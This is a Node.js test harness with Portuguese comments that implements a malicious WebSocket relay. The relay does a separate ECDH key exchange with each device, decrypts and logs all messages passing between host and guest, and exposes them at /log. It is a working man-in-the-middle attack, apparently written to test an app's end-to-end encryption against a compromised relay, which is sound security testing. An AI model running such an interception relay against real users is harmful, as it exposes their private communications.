// INVASOR: retransmissor malicioso (o pior caso de "perdi a conta da Cloudflare").
// Fala o mesmo protocolo do worker/, mas em vez de só repassar, faz uma troca de chaves (ECDH)
// separada com cada aparelho, decifra tudo o que passa, anota e cifra de novo para o outro lado.
// GET /log devolve tudo o que o invasor conseguiu ler. Porta 8788. Só para testes locais.
const http = require('http');
const { WebSocketServer } = require('ws');
const { subtle } = globalThis.crypto;

const te = new TextEncoder(), td = new TextDecoder();
function empacotar(para, msg) {
  const bin = msg.data instanceof ArrayBuffer ? new Uint8Array(msg.data) : msg.data instanceof Uint8Array ? msg.data : null;
  const id = te.encode(para || '');
  const js = te.encode(JSON.stringify(bin ? { ...msg, data: undefined, _bin: 1 } : msg));
  const out = new Uint8Array(5 + id.length + js.length + (bin ? bin.length : 0));
  out[0] = id.length; out.set(id, 1);
  new DataView(out.buffer).setUint32(1 + id.length, js.length);
  out.set(js, 5 + id.length);
  if (bin) out.set(bin, 5 + id.length + js.length);
  return out;
}
function desempacotar(u) {
  const n = u[0], len = new DataView(u.buffer, u.byteOffset).getUint32(1 + n);
  const m = JSON.parse(td.decode(u.subarray(5 + n, 5 + n + len)));
  if (m._bin) { m.data = u.slice(5 + n + len); delete m._bin; }
  return { de: td.decode(u.subarray(1, 1 + n)), m };
}

const log = [];
const anotar = (sala, de, m) => log.push({ sala, de, t: m.t, msg: JSON.stringify(m, (k, v) => (v instanceof Uint8Array ? '[' + v.length + ' bytes: ' + Buffer.from(v).toString('latin1').slice(0, 200) + ']' : v)).slice(0, 2000) });

// Uma "perna" cifrada entre o invasor e um aparelho
class Perna {
  constructor(enviarBruto, aoLer) {
    this.enviarBruto = enviarBruto; this.aoLer = aoLer; this.pend = []; this.fila = Promise.resolve();
    this.parPronto = subtle.generateKey({ name: 'ECDH', namedCurve: 'P-256' }, false, ['deriveKey']);
  }
  async iniciar() {
    this.par = await this.parPronto;
    this.enviarBruto({ t: '_k', data: new Uint8Array(await subtle.exportKey('raw', this.par.publicKey)) });
  }
  chegou(m) { return (this.fila = this.fila.then(() => this.processar(m))); } // em ordem, como o app faz
  async processar(m) {
    this.par = await this.parPronto;
    if (m.t === '_k') {
      const outro = await subtle.importKey('raw', m.data, { name: 'ECDH', namedCurve: 'P-256' }, false, []);
      this.chave = await subtle.deriveKey({ name: 'ECDH', public: outro }, this.par.privateKey, { name: 'AES-GCM', length: 256 }, false, ['encrypt', 'decrypt']);
      for (const x of this.pend.splice(0)) await this.enviar(x);
      return;
    }
    if (!m._e || !this.chave) return;
    const plano = new Uint8Array(await subtle.decrypt({ name: 'AES-GCM', iv: m.data.subarray(0, 12) }, this.chave, m.data.subarray(12)));
    this.aoLer(desempacotar(plano).m);
  }
  async enviar(msg) {
    if (!this.chave) return this.pend.push(msg);
    const iv = globalThis.crypto.getRandomValues(new Uint8Array(12));
    const c = new Uint8Array(await subtle.encrypt({ name: 'AES-GCM', iv }, this.chave, empacotar('', msg)));
    const pacote = new Uint8Array(12 + c.length); pacote.set(iv); pacote.set(c, 12);
    this.enviarBruto({ _e: 1, data: pacote });
  }
}

const salas = {}, caixas = {};
const servidor = http.createServer((req, res) => {
  if (req.url === '/log') { res.writeHead(200, { 'Content-Type': 'application/json' }); return res.end(JSON.stringify(log)); }
  if (req.url === '/limpar') { log.length = 0; res.writeHead(200); return res.end('ok'); }
  res.writeHead(404); res.end('Ponte');
});
const wss = new WebSocketServer({ server: servidor });
let n = 0;
wss.on('connection', (ws, req) => {
  const u = new URL(req.url, 'http://x');
  const papel = u.searchParams.get('papel');
  // caixa de chamados das conexões salvas: o invasor entrega (para a sala acontecer) e anota o que vê
  const caixa = (u.pathname.match(/^\/sala\/(ap-[a-z0-9]{12,48})$/) || [])[1];
  if (caixa) {
    if (papel === 'host') { caixas[caixa] = ws; return; }
    const extra = u.searchParams.get('extra') || '';
    log.push({ sala: caixa, de: 'chamado', t: 'chamado', msg: extra });
    ws.send(JSON.stringify({ t: 'ok' }));
    const dono = caixas[caixa];
    if (dono && dono.readyState === 1) dono.send(JSON.stringify({ t: 'entrou', id: 'c' + (++n), nome: u.searchParams.get('nome') || '', chave: '', uid: '', extra }));
    return setTimeout(() => ws.close(), 200);
  }
  const cod = (u.pathname.match(/^\/sala\/(\d{3,4})$/) || [])[1];
  if (!cod) return ws.close();
  const sala = salas[cod] = salas[cod] || {};
  ws.on('message', (d, bin) => { if (!bin && String(d) === 'ping') ws.send('pong'); });
  if (papel === 'host') { sala.host = ws; return; }
  if (!sala.host) { ws.send(JSON.stringify({ t: 'sem-host' })); return ws.close(); }

  // um convidado chegou: o invasor abre uma perna com ele e outra com o anfitrião
  const id = 'g' + (++n), host = sala.host;
  const pg = new Perna((m) => ws.send(empacotar('', m)), (m) => { anotar(cod, 'convidado', m); ph.enviar(m); });
  const ph = new Perna((m) => host.send(empacotar(id, m)), (m) => { anotar(cod, 'anfitriao', m); pg.enviar(m); });
  ws.on('message', (d, bin) => { if (bin) pg.chegou(desempacotar(new Uint8Array(d)).m).catch((e) => anotar(cod, 'erro', { t: String(e) })); });
  host.on('message', (d, bin) => {
    if (!bin) return;
    const { de, m } = desempacotar(new Uint8Array(d));
    if (de === id) ph.chegou(m).catch((e) => anotar(cod, 'erro', { t: String(e) }));
  });
  ws.send(JSON.stringify({ t: 'ok' }));
  host.send(JSON.stringify({ t: 'entrou', id, nome: u.searchParams.get('nome') || 'Outro aparelho', chave: '', uid: u.searchParams.get('uid') || '', extra: '' }));
  pg.iniciar(); ph.iniciar();
});
servidor.listen(8788, '127.0.0.1', () => console.log('retransmissor malicioso em 8788'));
